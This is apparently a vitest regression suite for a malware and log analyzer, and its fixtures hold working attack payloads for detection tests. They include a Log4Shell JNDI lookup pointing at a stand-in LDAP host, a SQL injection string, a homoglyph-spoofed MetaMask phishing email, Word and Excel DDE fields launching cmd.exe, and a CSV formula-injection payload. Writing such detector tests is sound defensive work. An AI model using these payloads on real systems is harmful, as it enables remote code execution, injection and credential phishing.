import { describe, expect, it } from 'vitest';
import { strToU8, zipSync } from 'fflate';
import { analyzeBinaryOrFile } from '../artifactAnalyzer';
import { analyzeTextDeep } from '../textAnalyzer';

describe('Real-World Wild Malware & Scale Regression Suite', () => {
  it('detects Log4Shell / SQLi hidden past 1.2 MB in a 1.5 MB WAF attack log (no 512 KB silent truncation)', () => {
    const filler = `2026-12-30T00:01:00Z 10.0.1.15 GET /api/health HTTP/1.1 200 128 "kube-probe/1.28"\n`;
    const attack = `2026-12-30T00:15:01Z 198.51.100.77 POST /login HTTP/1.1 403 512 "\${jndi:ldap://198.51.100.77:1389/Exploit}" "admin' UNION SELECT 1,2,3--"\n`;
    const bigLog = filler.repeat(15000) + attack + filler.repeat(500); // > 1.2 MB before attack!
    expect(bigLog.length).toBeGreaterThan(1_200_000);

    const res = analyzeTextDeep(bigLog, 'waf_1.5MB.log');
    expect(res.findings.some((f) => f.id === 'TXT-04')).toBe(true); // JNDI
    expect(res.findings.some((f) => f.id === 'TXT-06')).toBe(true); // SQLi
    expect(res.iocs.publicIps).toContain('198.51.100.77');
    expect(res.riskScore).toBeGreaterThanOrEqual(50);
  });

  it('detects wild phishing Homoglyph spoofing (Cyrillic MetaMask / Greek Ledger) & Brand-Domain mismatch', () => {
    const wildEml = `Received: from relay.evil.test ([198.51.100.44]) by mx.corp.local
Authentication-Results: mx.corp.local; spf=pass; dkim=pass; dmarc=pass
From: M\u0435t\u0430M\u0430sk-Team <no-reply@wellnessliving.com>
To: victim@corp.local
Subject: Enable 2FA Immediately
MIME-Version: 1.0
Content-Type: text/plain; charset=utf-8

Please verify your wallet immediately.`;
    const res = analyzeBinaryOrFile('metamask_homoglyph.eml', strToU8(wildEml), 'file');
    expect(res.format).toBe('EML');
    expect(res.email?.headers.spoofingWarnings.some((w) => w.includes('Homoglyph'))).toBe(true);
    expect(res.email?.headers.spoofingWarnings.some((w) => w.includes('MetaMask'))).toBe(true);
    expect(res.findings.some((f) => f.id === 'eml_spoof' && f.severity === 'critical')).toBe(true);
  });

  it('detects Word OOXML split-run <w:instrText> DDEAUTO & Excel xl/externalLinks <ddeLink> attacks', () => {
    const ddeDocx = zipSync({
      '[Content_Types].xml': strToU8('<Types></Types>'),
      'word/document.xml': strToU8(
        `<w:document><w:body><w:p><w:r><w:instrText>DDEAUTO c:\\windows\\system32\\cmd.exe "/k calc.exe"</w:instrText></w:r></w:p></w:body></w:document>`,
      ),
    });
    const resWord = analyzeBinaryOrFile('dde-test.docx', ddeDocx, 'file');
    expect(resWord.format).toBe('Office');
    expect(resWord.findings.some((f) => f.id === 'word_dde_field' && f.severity === 'critical')).toBe(true);

    const ddeXlsx = zipSync({
      '[Content_Types].xml': strToU8('<Types></Types>'),
      'xl/workbook.xml': strToU8('<workbook></workbook>'),
      'xl/externalLinks/externalLink1.xml': strToU8(
        `<externalLink><ddeLink ddeService="cmd" ddeTopic="/c calc.exe"/></externalLink>`,
      ),
    });
    const resExcel = analyzeBinaryOrFile('dde-test.xlsx', ddeXlsx, 'file');
    expect(resExcel.format).toBe('Office');
    expect(resExcel.findings.some((f) => f.id === 'excel_dde_formula' && f.severity === 'critical')).toBe(true);
  });

  it('detects CSV & SpreadsheetML 2003 formula DDE command injection', () => {
    const csv = `=cmd|'/k \\..\\..\\..\\Windows\\System32\\calc.exe'!A0\r\n`;
    const res = analyzeBinaryOrFile('invoice.csv', strToU8(csv), 'file');
    expect(res.findings.some((f) => f.id === 'SCR-06B' && f.severity === 'critical')).toBe(true);
  });
});
